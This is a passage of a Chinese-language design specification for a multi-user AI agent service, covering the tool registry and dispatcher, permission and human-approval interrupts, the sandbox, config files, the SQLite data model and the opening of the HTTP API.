- **`ToolResult.artifact_id` 是 `str` 不是 `UUID`**：全仓 id 走 TEXT 正典形
  （`db/_common.as_entity_id`，与 T5.1 定 `Event` 信封同一条理由）。

# app/tools/registry.py —— 由 snapshot 构建（T6.1）
ToolRegistry = frozen value：bindings(仅 enabled+有 handler+过预算) / disabled(name→原因) /
  unimplemented / issues(warning) / config_version
  · catalog() → tuple[ModelTool]，**按 name 排序**（同能力集必须渲染出同一批 prompt 字节）
  · lookup(name) → ready|disabled|unimplemented|unknown —— 四者对模型是四种指令
  · validate_args(name, str|Mapping) → ArgsOutcome（值，不抛）：""/"{}"=无参、非 JSON/非对象/
    超长/字段错各自具名 code，错误文本按条目数与总长双重截断且**不回显输入值**（§8.6）
  · 冲突/越权：同名、builtin 不在 `BUILTIN_TOOL_NAMES`（那样就没有 enabled 位可关）、
    plugin 冒用 `mcp__` 前缀（会被它不在册的 mcp.yaml 门控）→ 收集全部后抛 ToolRegistryError
  · 预算：builtin 的 description/schema 超限 = error（那是被评审的代码）；外部 = 排除该工具 +
    warning（那不是我们的文本，且它会进每一次请求）

# app/tools/dispatcher.py —— 执行 + 记账（T6.2）
ToolDispatcher = 每 run 一个，实现 ToolRunner（接缝 `ToolOutcome`/`ToolRunner` 已移到
  `app/tools/base.py`：契约归工具层，loop 只是消费者并保留再导出）
  · **调度**：`concurrency_safe` 是唯一输入 —— 按模型顺序切段，连续 safe 段并行
    (`gather`)，其余每段一个；段间按序等待 ⇒ 写不会与它前后的读重叠。`kind`/`destructive`
    不参与调度（两个权威迟早对不上，而对不上的表现是撕裂的文件）。
  · **行生命周期**：`start(pending)` → `mark_running(running, 此刻才写 started_at)` →
    `finish(终态)`；后两步都是 compare-and-set（`status IN (…)` 写在 WHERE 里），
    终态是吸收态。`cancelled` 是 §6 CHECK 里 T6.2 新加的第 6 个值（与 `failed` 分开：
    取消是意图不是工具错误，T13.7 的审计演练要能不解析文本就回答"哪一步被什么拦住"）。
  · **超时**：`asyncio.timeout(limits.timeout_s)`（不是 `wait_for`）—— 外层被 cancel 时
    它抛 `CancelledError` 而不是把取消误读成超时；handler 一定收到取消（无僵尸）。
  · **预算/spill**：`truncate_text` 按字节切、`errors="ignore"` 解 ⇒ 不把 U+FFFD 塞进
    历史；`omitted` 按**实际显示**的字节数算（否则标记里的数字加起来不等于总数）；
    整体落 `tool_output` artifact（内容寻址，handler 自己已存过就复用），
    id 同时进 `tool_call.artifact_id` 与 `ToolOutcome.artifact_id` → `message_part.artifact_id`
    （那是 FK，所以只能报真存过的）。spill 失败**只降级不失败调用**。
  · **M7 接缝**：`ToolGate.decide(ctx, spec, args)` 在 args 校验后、handler 前；缺省无
    gate ⇒ `permission_effect` 记 NULL（"没人检查过"与"检查过且放行"是两个事实）。
    gate 自己抛异常 ⇒ **fail closed**：调用记 `failed` 并说明是权限检查坏了，绝不放行、
    也绝不留下悬空行。`deny` 永不进入 `running`（所以被拒的调用没有 started_at）。
  · **异常边界**：普通 handler 异常 = 失败结果（模型能读能改）；`ToolContractError`
    = 我们的 bug ⇒ 先落终态行再重抛（T4.4 的口径：traceback 必须活到日志）；
    `CancelledError` 永不转成结果（不变量#3）。未知/被禁/未实现的名字**不写行**：
    `namespace`/`kind` 是 NOT NULL CHECK 列，注册表对这些名字一无所知，编一个值就是把
    审计键写脏，而拒绝本身已经到达模型与事件流。

# app/permissions/types.py
# —— T7.1/T7.3 落地口径 ——
#   Decision 复用 config.schema.PermissionEffect（同一 {allow,ask,deny}，不另造
#   平行 Literal 词表）。PermissionRuleRef 携 source + index + 可选 line：
#   T7.3 给 loader 加了 permissions 文档的 yaml.compose 行号定位，operator 规则
#   的 label 从此是 `file:line`（可点开编辑的那行），无行号来源（插件贡献、
#   mode_presets）退 `source#index`。PermissionResult 落 T7.3（见 engine.py），
#   但为 **frozen dataclass 非 BaseModel**（无序列化消费者，本包一致用 dataclass）；
#   suggested_grant + T7.4 新增的 grant_pattern 由 SessionGrantStore 填充，
#   __post_init__ 钉住三字段的一致性；suggested_rule_yaml 已随 T7.5 取消而删字段。
#   受众（§13-D6）：reason 会经 GateDecision 进 tool result content（模型可读），这
#   是故意的——note 与 pattern 就是写给被拦下的人看的；T7.6 已去掉**配置身份**
#   （`file:line`、`#index`、文件名），出处指针只留在 tool_call.rule_source 列。
class PermissionResult:               # frozen dataclass
    decision: PermissionEffect
    rule: PermissionRuleRef | None   # 指向 config 文件 + 行/序号，不指向 DB 行
    mode: PermissionMode
    reason: str
    suggested_grant: Literal["once","session"] | None = None  # 仅 ask 非 None（T7.4）
    grant_pattern: str | None = None  # T7.4：已被记住 / 可被记住的 pattern（§4 草图未列）

# app/hooks/types.py
class HookOutcome(BaseModel):     # 单个 hook 的结果
    event: HookEvent
    action: Literal["continue","block","modify","inject"]
    reason: str | None
    updated_input: dict | None
    additional_context: str | None
    stop: bool

# app/sandbox/base.py
class Sandbox(Protocol):
    async def ensure(self, ws: Workspace) -> SandboxInfo          # 建/复用容器
    async def exec(self, ws, *, argv: list[str], cwd: str | None,
                   env: dict[str,str], timeout_s: float) -> ExecResult
    async def release(self, ws) -> None
# 实现：DockerSandbox(生产) / LocalSandbox(仅 dev, 需 ALLOW_LOCAL_SANDBOX=1) / FakeSandbox(测试)

# app/hitl/interrupts.py —— T8.1 落地
class Interrupt(BaseModel):
    # 草图 uuid 字段改为 canonical str ids（与全部线格式模型同源）；模型带行全事实集
    # （tool_call_id/response/created_at/resolved_at/resolver_user_id）。
    id: str; run_id: str; type: Literal["permission","question","plan_approval","elicitation"]
    prompt: dict            # 前端渲染所需结构化内容（§13-D6：不得含配置身份）
    status: Literal["pending","resolved","expired","cancelled"]
    timeout_at: datetime
class InterruptService:     # 取代草图的模块级函数：waiter registry 是进程态，得有处安放
    async def raise_interrupt(...) -> Interrupt
    # 写 DB → running→awaiting_input → INTERRUPT_RAISED → await Future（asyncio.timeout 界住）
    async def resolve(principal, iid, *, response) -> Interrupt
    # CAS 幂等（重放读回首个答案）+ 唤醒在世 waiter；无 waiter 只落库 = 重启常态
# DEFAULT_INTERRUPT_TIMEOUT_S = 1800（模块默认，参数可覆盖；升格 settings 另批）
# 事件的 expired/cancelled 结局借 interrupt.resolved 载荷的 status 字段表达（词表冻结）。
# InterruptRepo（app/db/interrupts.py）：settle 全 CAS、输家采纳行；expire_overdue 为 boot
# 的 no-principal sweep，与 reclaim_active 同受"不可从 app/api 到达"守卫。
# T8.2 增（机制层不动语义，只补两个读/等入口）：
#   has_waiter(iid) —— 行 pending 只说明没人答，不说明本进程有没有人在等；resolve 侧据此
#     区分「唤醒在世 waiter」与「需要 rebuild task」。
#   await_open(principal, iid, run_id, thread_id) —— 重启后对**已存在**的 pending 行重新
#     挂等待：不再建行、不再发 interrupt.raised（公告是"何时问的"的事实，重连客户端从
#     event_log/GET /interrupts 读），倒计时取行上的 timeout_at（重启不许延长等待）。
#   InterruptRepo.latest_for_tool_call —— 已答记录按调用行读回（续跑交付答案的键）。

# app/hitl/prompts.py —— T8.2 落地：interrupt.prompt_json / response_json 的线词表
class PermissionPrompt(BaseModel):   # 冻结、extra=forbid：行会活得比代码久
    tool: str; kind: str; target: str | None; mode: str; reason: str
    grant_pattern: str | None; scopes: list[Literal["once","session"]]
    # §13-D6：字段集里**没有**能装配置身份的位置（rule_source/文件名/行号/YAML）；
    # reason 带机制名 + 规则 note + pattern，target 超 PROMPT_TARGET_MAX_CHARS 时带
    # 显式截断标记（整条调用在 tool_call.args_json 里，卡片只摘要）。
class PermissionAnswer(BaseModel):
    decision: Literal["allow","deny"]; scope: Literal["once","session"] | None
    # 无 pattern 字段（客户端自带 pattern = 一次点确认扩权）；无自由文本 reason
    # （浏览器能填的文本会进模型上下文 = 带按钮的注入通道）。

# app/hitl/permission.py —— T8.2 落地：permission 这一类的两侧策略（不是机制）
class PermissionApprovals:
    async def await_approval(*, ctx, spec, decision, tool_call_id) -> Approval   # run 侧
    # 三分支由 tool_call 行上已有的 interrupt 决定：无→建行等待；已终态→直接采纳（重启
    # 常态）；仍 pending→await_open 重新挂上（一批两问、只答其一时不许二行）。
    async def answer(principal, iid, *, response, scope, ip) -> Resolution        # 答案侧
    # 先 CAS 落行，再 mint grant，再写 audit（approve/deny + session_grant）；replay 不再
    # mint/不再补审计；grant 的 pattern 只读行、generation 在世取 run.config_version、
    # 续跑取当前代（§13-D4）；needs_resume 只报告不擅自重建。

# app/hitl/prompts.py 续（T8.3 加 question 这一类的两个形状）
class QuestionItem(BaseModel):  # QuestionPrompt{questions: 1..4}；QuestionOption{label,description}
    question: str; header: str | None; options: list[QuestionOption]  # 2..4
    multi_select: bool; allow_other: bool = True   # Other 是服务端给的逃生门，模型无权关
class QuestionAnswer(BaseModel):  # QuestionAnswerItem{index, selected, other}
    answers: list[QuestionAnswerItem]   # 无 scope：问一句不记住任何东西
# 边界值（1-4 问 / 2-4 选项 / 各字段长度）**住在 app/tools/builtin/ask.py**：那些数字是
# provider schema 要显示给模型的东西，prompts.py 反向 import 它们（hitl→tools 合法，
# tools→hitl 被守卫禁），于是行与 schema 只有一份真相；行的上限之和远小于
# INTERRUPT_JSON_MAX_CHARS（64 KiB 那道墙是抛异常、不是截断）。
# 与 PermissionAnswer"无自由文本"的刻意分歧：这里的 other 就是用户对自己 agent 说话
# （与 chat 输入同一身份），回灌时经 wrap_untrusted 中和控制标记 —— 要界、不要禁。

# app/hitl/questions.py —— T8.3 落地：question 这一类的两侧策略
class QuestionAsks:
    async def ask(*, ctx, tool_call_id, args) -> QuestionReplies   # run 侧（handler 内）
    # 同 T8.2 的三分支（无→建行；已终态→采纳；仍 pending→await_open）。差别是等待发生在
    # tool_call 行已 running 之后——所以 QuestionReplies 带 waited_ms（行的跨度），由
    # dispatcher 经 ToolResult.metadata 读走、退给 run 墙钟。cancelled 的行不返回值而是
    # 抛 CancelledError（intent 不是 result，不变量#3）。
    async def answer(principal, iid, *, response, scope) -> Resolution  # 答案侧
    # 校验全部读 server 侧那行的 prompt（label 必须是被 offer 过的、单选取一、index 一一
    # 对应）——与"不接受客户端自带 pattern"是同一条纪律。**不 mint grant、不写 audit**：
    # §8.9 的身份要求由 interrupt.resolver_user_id 满足，AuditAction 的 approve/deny 专指
    # 权限结局，为"答了一题"新造 action 会让 T13.7 的审计把偏好读成授权。

# app/hitl/answers.py —— T8.3 落地：一个 /resolve 端点、四类 interrupt 的分发处
class InterruptAnswers:
    async def answer(principal, iid, *, response, scope, ip) -> Resolution
    # 先读行拿 type 再分发（**行决定处理器，不是 payload 的形状决定**）；未落地的类型给
    # 400 并指名里程碑。多出来的那次按主键读是有意的：type 不可变、settle 才是仲裁。
    async def list(principal, **fields) -> list[Interrupt]   # 刻意不分 kind：角标数的是等待
# Resolution 自此住 app/hitl/interrupts.py（机制层）：它描述"一次 resolve 请求做了什么"，
# 四类共用；permission 独有的两个字段（scope/grant_pattern）对问句就是 None。

# app/tools/builtin/ask.py + ToolSpec/ToolContext 的两处新契约（T8.3）
class ToolSpec:  self_bounded: bool = False
    # "handler 自带耐久截止，dispatcher 不套 per-call asyncio.timeout"。原为 HITL 工具而设
    # （两个钟赛跑会把 run 行留在 awaiting_input 直到下次开机回收，见 base.py 字段文档），
    # T10.2 起第三个持有者是 `task`：它的截止是"子 run 自己的 budget"，任何 config 文件都
    # 表达不出那个数。**仍由 test_tools_exec.py 按名字钉住谁能声明**——清单从两个变三个是
    # 一次评审事件，不是一次顺手加字段；同时该 flag 的续跑副作用被写清：running 的
    # self_bounded 行在 resume 时会被重派（HITL = 认领人已给的答案，task = 起一条**新的**子
    # run，因为原先那条已被开机回收证明死了），这是有意取舍，理由在 base.py。
class ToolContext:  questions/plans/subagents: object | None; tool_call_id: int | None
    # questions 与 sandbox 同姿态（tools 层不得 import hitl → 协议 + 运行时形状检查住在
    # ask.py，先例 _exec.SandboxLike/sandbox_of）；tool_call_id 是 dispatcher 已握着建行
    # 返回的 row id，交互式工具靠它把 interrupt 挂到这次调用上（续跑读回的键）。
    # T10.2 的 `subagents` 是同一形状的第三例：协议 `TaskChannel` 住在 task.py，实现
    # `SubagentSpawner` 住在 app/agent/spawn.py（tools 层不得 import 装配层），
    # `None` = 这个 dispatcher 不是 assembly 建的 ⇒ 可读的拒绝，不是编造一个子 run。
class ToolFailure: … | "hitl_unavailable" | "subagent_budget"
    # 与 sandbox_unavailable 对称：部署事实。subagent_budget 是 T10.2 唯一新增的码——
    # "被一条限制拦下"与"工具坏了"在 T13.7 的审计里是两个问题；其余拒绝复用既有码。

# app/hitl/plans.py —— T8.4 落地：plan_approval 这一类的两侧策略
class PlanModes:
    async def enter(*, ctx, args) -> PlanDecision      # 变严：无 interrupt，写 store + 审计
    async def request(*, ctx, tool_call_id, args) -> PlanDecision   # 变松：等一个人挑目标 mode
    # 同 T8.2/T8.3 的三分支，但**采纳已终态的行时按行重落 effect**（答案若在旧进程里落过、
    # store 已随进程死了，就由行自己重建），并对"本进程已落过这条审批"按 (iid, 代次) 去重审计。
    async def answer(principal, iid, *, response, scope, ip) -> Resolution
    # 次序是安全次序：行 CAS → effect → audit，全部受 recorded 闸（replay 不重落、不重审）；
    # mode 只认行上 modes；无 run 行 ⇒ 无处可落（effect 的 key 不能由请求提供）；
    # prompt 读不懂 ⇒ 答案落库但**不切 mode**（降级方向是变严）。
def offered_modes(snapshot) -> tuple[PermissionMode, ...]   # (default, acceptEdits) ∩ allowed_modes，
    # 永不含 plan（正离开）与 bypass（§13-D6 运维档）；空集 ⇒ 工具回状态答复而不建 wait。

# app/permissions/thread_modes.py —— T8.4 落地：会话级 mode 覆盖（第二个内存授权）
class ThreadModeStore:      # (user, thread) -> (mode, generation)，照 grants 的姿态：
    # 有界 + LRU + prune-on-sight + 无计时器 + 不写库；写入时把 mode 过一遍枚举（StrEnum 的
    # "裸串 == 成员"陷阱会让 bypass 绕过 is 比较，故归一化在写、判落在读）。
def enforceable(snapshot, mode) -> bool         # 唯一的那条规则：非 bypass 且 ∈ allowed_modes
def enforceable_mode(store, *, snapshot, user_id, thread_id) -> PermissionMode | None
def resolve_thread_mode(store, *, snapshot, user_id, thread_id, fallback) -> PermissionMode
    # 三个读者都只走它（引擎 / ContextBuilder 的 mode_source / 装配的出生值）：夹紧而非抛，
    # 因为其中之一在每轮渲染提示词，一个 raise 会把 live run 变成 run.failed。

# app/tools/builtin/plan.py —— T8.4 落地：两个工具的声明与回灌文本
class PlanChannel(Protocol): enter(...) / request(...)   # ctx.plans，形状检查同 question_channel
class PlanDecision: status ∈ {switched, declined, expired, noeffect} + mode/code/waited_ms
    # 永不从通道里抛（调度器只捕 CancelledError/ToolContractError，别处漏出去就是
    # 行留 running + run 留 awaiting_input 的挂死态）。

# app/permissions/grants.py —— 取代原 DB 规则表（T7.4 落地）
class SessionGrant:           # frozen: user_id + thread_id + pattern + generation
class SessionGrantStore:      # (user, thread) → {pattern: 编译后的 ParsedPattern}
    """不落库，因此不存在'运行时写的规则'变成隐式配置。存活边界 = 进程 × 快照代次：
    generation 是 key 的一部分（§13-D4），reload 后旧条目既匹配不上也会被顺手清掉，
    所以不需要 SIGHUP 钩子也不需要 TTL 计时器。匹配复用 rules 的 allow 语义
    （复合目标必须单条 pattern 全覆盖，不并集）。"""
```

---

## 5. 配置文件与目录（r2 新增）

```
config/                              # 随项目提交，服务只读
  settings.yaml                      # provider: base_url / api_key(${env:OPENAI_API_KEY}) / model_name
                                     #   + temperature/max_tokens/top_p/timeout/retries/allowed_models
                                     #   + image_models（M14：可进图片模态的模型名列表，空=不发图，
                                     #     必须 ⊆ allowed_models ∪ {model_name}，config-check 钉）
                                     # limits: max_turns / wall_clock / per_user_daily_tokens /
                                     #   global_hourly_tokens（全局 key 的唯一硬闸门，§8.10）
                                     # sandbox: memory/cpus/pids_limit, network_mode(**none 默认**|
                                     #   internal|per_user_bridge), max_live_containers, idle_ttl_s,
                                     #   pip_index_url/apt_mirror（仅 build 期与开了网络时才用）
                                     # registration: open(bool) / per_ip_rate / per_ip_daily
                                     # attachments: max_file_bytes / max_per_message /
                                     #   max_images_per_message(缺省 3) / staged_ttl_s（M14/ADR-016：
                                     #   上传限额与未消费 staged 的清理周期）
                                     # permissions: allowed_modes（default_mode 归 permissions.yaml，T7.1 收口）
  tools.yaml                         # 内置工具 enabled、timeout_s、max_result_bytes、参数上限、
                                     #   http_fetch 免卡/硬拒名单与 unlisted（ADR-017）、bash 硬超时
  permissions.yaml                   # default_mode + policy(disallow_bypass) + mode preset 覆写 +
                                     #   rules: [{effect, pattern, note?, source?}]
  hooks.yaml                         # hooks: [{event, matcher, kind: command|python, target,
                                     #           timeout_ms, on_timeout, enabled}]
  mcp.yaml                           # servers: [{name, transport, command/args/env, url/headers,
                                     #           requires_approval, enabled, connect_timeout_s}]
  plugins.yaml                       # plugins: [{name, path, enabled, trusted}]
  skills/<slug>/SKILL.md             # frontmatter(name/description/when_to_use/allowed_tools/model/version) + 正文
  skills/<slug>/references/*.md      # 附属资源：模型用 `skill_load(slug, resource=…)` 取，
                                     #   限该技能目录内（realpath 包含性，符号链接不跟随）；
                                     #   **不挂载进容器** ⇒ 能读不能执行（§8.4，作者视角见 docs/skills.md）
  agents/<name>.md                   # frontmatter(name/description/tools/exclude_tools/model/max_turns/
                                     #            permission_mode/timeout_s) + 系统提示正文
  plugins/<name>/.vanilla-plugin/plugin.json   # {name,version,min_service_version,skills[],agents[],
                                     #            mcpServers[],hooks[],tools[],pythonEntryPoints[]}
  plugins/<name>/{skills,agents,hooks,mcp}/...  # 插件贡献的资源
  *.local.yaml                       # 可选的本地部署覆盖（可能含明文 secret），不入库；
                                     #   仅当 CONFIG_ALLOW_LOCAL=1 生效（.gitignore 已覆盖，T0.1a）
```

- **`${env:VAR}` 展开**：`mcp.yaml`/`hooks.yaml`/`plugins.yaml` 里的 secret、path 一律用环境变量引用；配置文件**不得含明文密钥**，`make config-check` 有一条扫描规则（正则命中 `sk-` / PEM header / 长 base64 → error）。
- **路径全部相对仓库根**解析，禁止 `..` 越出 `config/`（skill 附属文件、hook 脚本、插件目录都受此约束）。
- `config/README.md` 说明每个文件职责 + 一次"新增能力"的完整改动清单（改哪几个文件、如何自检）。

---

## 6. 数据模型（SQLite）

`PRAGMA journal_mode=WAL; PRAGMA foreign_keys=ON; PRAGMA busy_timeout=5000;`
`schema_version(version, applied_at, name)` + `service/app/db/migrations/NNNN_*.sql` 顺序执行。

**只存运行时事实。** 相比 r1 删除：`permission_rule` `skill` `subagent_def` `mcp_server` `mcp_tool` `plugin` `plugin_resource` `hook` `secret` `settings` `sandbox_release`（r1 共 25 张 → 删 11 张 → 14 张；M14 增 `attachment` → 下表 15 张，已逐行核对）。

| 表 | 关键列 | 说明 |
|---|---|---|
| `users` | id, email UQ, pw_hash + pw_alg（编码格式由 §8.1 定义，`app/auth/passwords.py` 实现）, **status(active/disabled)**, max_concurrent_runs, daily_token_budget, created_at, last_login_at, register_ip | 多用户根。**无 `role` 列**（ADR-004：没有 admin 角色）。配额列在注册时从 `settings.yaml` 默认值落库，之后只能由 `scripts/set_user_quota.py` / `scripts/disable_user.py` CLI 改（无 HTTP 端点） |
| `sessions` | id, user_id FK, token_hash UQ, expires_at, last_seen_at, user_agent, ip | cookie 存原始 token，DB 只存 sha256 |
| `workspace` | id, user_id FK UQ, root_path, container_ref, container_state, idle_deadline, created_at | 沙箱运行态；限额/网络模式来自 `settings.yaml` |
| `thread` | id, user_id, workspace_id, title, model, temperature, permission_mode, status, created_at, updated_at, archived_at, last_run_id | `model`/`permission_mode` 是会话运行参数，写入前必须校验 ∈ snapshot.allowed_*。**T8.4 起本列仍是「建会话时的意图」，不是生效值**：plan 审批切换的 mode 住进程内存（`permissions/thread_modes.py`），本列**没有任何运行时写者**（无 PATCH 端点，`ThreadRepo.update` 只碰 title/last_run_id）。生效值由 `resolve_thread_mode` 现算，`GET /threads/{id}` 多一个 `effective_permission_mode` 字段报告它（两者不等 = 被切过；`permission_mode` 不变才让「重启回到行值」这句话成立） |
| `message` | id, thread_id, seq UQ(thread), role, run_id, created_at | 顺序由 seq 保证。**T10.2 起本表混装两种 run 的行**（用户自己开的与 `task` 派生的），因此"这条 thread 的历史"必须有唯一作者：`MessageRepo.list(root_runs_only=True)` 只回根 run 的行（供 `_history` 喂模型），默认读法仍回全部行（`GET /threads/{id}/messages` 是记录面）。子 run **没有** user 行 —— 它的 prompt 是模型写的，持久位置是父的 `tool_call.args_json`（§3 不变量#1 的"user 行属于用户的动作"）。**T8.6 起 `role='user'` 有两义**：开局一回合的行与 `/steer` 的引导行——两者都有 `run_id`（指向当时活跃的 run），区别只在 text part 的 payload 标签 `kind:'steer'`（`app/db/messages.py::STEER_MARKER_*`）。**没有为它加列**：筛选引导靠 `run_id + seq > watermark` 已唯一，标签是给读者（前端转录）的身份而非查询键；`render_history` 忽略未知 payload 键 ⇒ 加标签不改模型所见的字节（有用例钉住）。**时间契约（r3.105）**：系统提示词不含时刻（`context.py::_environment_text` 无时钟行），每条 user 行的 text part 尾部由服务端追加一行 `[Current time: YYYY-MM-DD HH:MM (UTC±HH:MM) Weekday]`（`app/agent/context.py::format_time_suffix`，服务器本地墙钟+显式偏移、分钟精度）；**写入即在行里、随行走完首次发送与所有重放**（live==replay 逐字节守卫因此天然成立），长度校验仍只针对用户原文（后缀是服务端固定开销，约 45 字符）；前端把它从显示文本剥掉、改为气泡上方居中的时间戳（`web/src/lib/time.ts` 镜像同一正则），标题派生同样先剥。格式是三读契约：provider 字节、前端剥离、测试守卫。行序是写入时刻的事实，所以引导行**可能**排在开调用的 assistant 行与答调用的 tool 行之间 —— 消费方的重排规则见 §4 `regroup_tool_answers` 与 §6.4（architecture）。 |
| `message_part` | id, message_id, type(text/tool_call/tool_result/thinking/image/file), body_json, artifact_id | part 化便于回放渲染。**M14 让 `image`/`file` 有了首写者**：上传的附件由 `submit` 写这两类 part，`body_json` = `{attachment_id, name, media_type, size, workdir_path}`（`workdir_path` 是 workspace 相对路径，即容器内 `/work/...`），`artifact_id` 对上传附件**留空**——artifact 是工具输出的内容寻址 store，不是用户文件的持有者（ADR-016） |
| `run` | id, thread_id, user_id, parent_run_id, agent_name, status, model, turn_count, max_turns, started_at, finished_at, error_code, in_tok, out_tok, cache_read_tok, cost_usd, cancel_requested, **config_version**, params_json | `config_version` 让"这轮用的哪套能力"可复现 |
| `event_log` | id INTEGER PK AUTOINCREMENT(cursor), run_id, thread_id, seq, ts, type, payload_json, source_run_id, visibility(ui/internal) | 真相流；retention 可裁剪 |
| `tool_call` | id, run_id, call_id, tool_name, namespace, kind, args_json, status, started_at, finished_at, duration_ms, exit_code, artifact_id, permission_effect, **rule_source**(file:line, 非 FK), **grant_scope**(once/session/none), error_message | 审计 + trace；`rule_source` 只作证据，不指回可写规则行。**三列都在 DB、无任何端点或事件读**：其中 `rule_source` 是**配置身份**，不进用户可见面（§13-D6）；`permission_effect`/`grant_scope` 若要在 T8.5 的 trace 视图展示，先定 visibility。**T8.4 定死了 plan 工具这两列的读法**：`exit_plan_mode` 获批时 `permission_effect='allow'`（引擎真的 allow 了——meta+read_only，不许伪造成 `ask`），`grant_scope=NULL`（mode 切换**不是** grant，它不 down 任何 ask 规则，也不该让 T13.7 的审计把「换了一档」读成「放宽了一条规则」）；「谁批准的、批到哪一档」在 `interrupt` 行与 `audit_log.thread_mode`，两列不重复它。T8.2 的两处变化：`args_json` 自此写**校验后的 dict**（审批卡摘要之外还要能取到整条调用；模型原文仍在 assistant part）；`grant_scope` 有了生产者（once/session 由审批答案决定），而被批准的调用 `permission_effect` 仍记 `ask`——「谁问的」与「答案值多少」是两个事实、两列。`status` 语义不变：**permission** 审批驻留期间就是 `pending`（`started_at` 仍 NULL，handler
一次都没跑）；**T8.3 的 `question` 驻留期间是 `running`**——`ask_user` 的执行就是等人回答，
所以行已进入 running，退掉人等待时间的是 `finish` 写的 `duration_ms`（= 实测 − 通道报告的
`waited_ms`）与 `ToolOutcome.waited_ms`，不是状态位。两者都是"这一列记录哪个事实"的同一套
纪律，不是新增的第三种状态。**status 定稿于 T6.2**：`pending`→`running`→`completed`/`failed`/`denied`/`cancelled`（`started_at` 由 `mark_running` 写，故被拒/未执行的行它是 NULL）；值集与 `app/db/tool_calls.py` 的 `TOOL_CALL_*` 由结构守卫钉成相等 |
| `interrupt` | id, run_id, tool_call_id, type, prompt_json, status, response_json, created_at, timeout_at, resolved_at, resolver_user_id | 所有 HITL（含权限）统一；**效果不落库**（session grant 在内存；T8.4 起还有第二个内存效果——plan 审批切换的 thread mode，同样只有行 + `audit_log` 留痕）。T8.1 首写者：终态一律 CAS（`response`/`resolver_user_id` 恰属于 `resolved`）；开机回收的 keep 判定读它的 `pending`；status/type 值集由迁移守卫钉成相等。T8.2 起 `tool_call_id` 有生产者（ask 驻留时写入）也是**续跑的读键**：`latest_for_tool_call` 读回已答记录，把「答案在进程死时到达」这件事从内存事实变成行事实。**T8.4 纠正了 T8.1 的一处猜测**：本列可空的类型是给 `elicitation`（T11.x，它确实没有调用）留的，而 `plan_approval` **写**它——由 `exit_plan_mode` 发起，不写就等于重启后找不到自己的答案，会为一次决定再开一张卡 |
| `artifact` | id, sha256 UQ, kind(tool_output/file/compact_summary), media_type, size, storage(path/blob), path, created_by_run_id | 大输出落盘 + 去重 |
| `attachment` | id, user_id, thread_id, display_name, media_type, size, sha256, workdir_path(workspace 相对), status(staged/consumed/discarded), created_at, consumed_at | **M14 新增（ADR-016）**。上传生命周期：staged（已落盘未消费）→ consumed（被某条 message 引用；`consume` 是 CAS，重复消费是 ConflictError 不是第二次写）→ discarded（TTL 清理）。"最先上传"的排序键 = `(created_at, id)`。不建 `message_id` 外键——哪个消息消费了它的事实反查 `message_part.body_json`，一事实一作者；`sha256` 只作审计，不据以去重（去重属 artifact store，附件的所有者是 workspace 文件） |
| `usage` | id, user_id, run_id, thread_id, model, in_tok, out_tok, cache_read_tok, cache_write_tok, cost_usd, tool_calls, created_at | 配额与看板 |
| `compaction` | id, thread_id, run_id, from_seq, to_seq, summary_artifact_id, tokens_before, tokens_after | 上下文压缩记录 |
| `audit_log` | id, user_id, ts, action, target, detail_json, ip | 登录/登出、grant=session、审批决定、reload、config-check 失败 |

---

## 7. HTTP API 与 SSE 协议

前缀 `/api/v1`。**鉴权豁免是显式白名单，不是路径前缀** —— 免 session 的端点只有：`POST /auth/login`、`POST /auth/register`（**开放注册**，受 per-IP 限速；可用 `settings.registration.open=false` 关闭）、`GET /healthz`。其余全部要求 session cookie，**包括 `/auth/me`、`POST /auth/logout`、`POST /auth/password`**（改密码必须有已认证 principal，绝不接受 body 里的 email 作为身份来源）。

**没有 `/admin/*`，没有 `require_admin`**（§13-D3：无 admin 角色）。运维动作全部走 shell：`python -m app.config dump`（完整诊断视图）、`kill -HUP <pid>`（reload）、`scripts/{list_users,set_user_quota,disable_user}.py`。两个刻意的取舍：

- **配置 reload 不是 HTTP 端点**。开放注册 ⇒ 任何互联网访客都能注册；若 reload 可被任意登录用户触发，就等于把"全局能力快照替换"变成 DoS/churn 面（且能探测出配置文件的抖动时机）。SIGHUP 只对有进程所有权的人有效，天然对齐 ADR-015 的"变更者是运维"。
- **完整能力面不再通过 HTTP 暴露**。`GET /config/report`（来源 sha256、hook matcher、MCP command/args/env 名、plugin 路径）挪到 CLI；用户侧只留 `GET /capabilities` —— 我能调用什么（名称 + 描述），而不是"这套系统怎么搭起来的"。给开放注册用户一张攻击目标地图没有好处。

| 方法 | 路径 | 说明 |
|---|---|---|
| POST | `/auth/register` `/auth/login` `/auth/logout` `/auth/password` | register 开放（无邀请码、无首账号特权），per-IP 限速 + 每日配额，成功 201 且**不签发 session**（注册即可登录是 T3.3 的验收，下一步就是 login）；`status` 仅运维 CLI 可改；`logout` 只吊销本次会话，`password` 需当前口令并吊销其余会话（T3.2） |
| GET | `/auth/me` | 当前用户 + 能力位（T3.2 落地口径：身份 + 本人配额 + 会话到期时间；能力面本身仍只在 `/capabilities`，无 role 字段） |
| POST | `/threads` | 建 thread（`model`/`permission_mode` 需在 snapshot 允许集合内） |
| GET | `/threads` `/threads/{id}` `/threads/{id}/messages` | 列表（游标分页：`?cursor=` 是 `(updated_at,id)` 的 base64url 不透明串，满页才给 `next_cursor`）/详情（带 `active_run`；`?with_active_run=false` 省掉那次读；**T8.4 起还带 `effective_permission_mode`** = 本进程此刻真正执行的档，无切换时等于 `permission_mode`，两者不等即「被 plan 审批切过」——加这个字段是因为免审的 `enter_plan_mode` 会把会话收紧成只读，看不见又解不开就是陷阱；只有 Detail 有它，列表不做每行的内存查找）/历史（`?after_seq=&limit=` 正向翻页） |
| POST | `/threads/{id}/messages` | `{content, attachments, client_msg_id}` → **202 + `{run_id}`**；重复 `client_msg_id` ⇒ 同一 `run_id`（幂等重放，不建新行）；同 thread 已有 active run ⇒ **409**；存储文本 = 用户原文 + 时间后缀行（§6 message 行的时间契约）；`attachments` = 保序 `[{attachment_id}]` 引用列表（**T14.5 落地**：先经 `POST …/attachments` 上传 staged，发消息时按用户意图顺序消费并写 `image`/`file` parts；未知/非本 thread/已被占 ⇒ **400 具名 code**；M14 之前的行为是 `attachments` 非空即 **422 `unsupported_field`**，字段形状自此才真正定稿） |
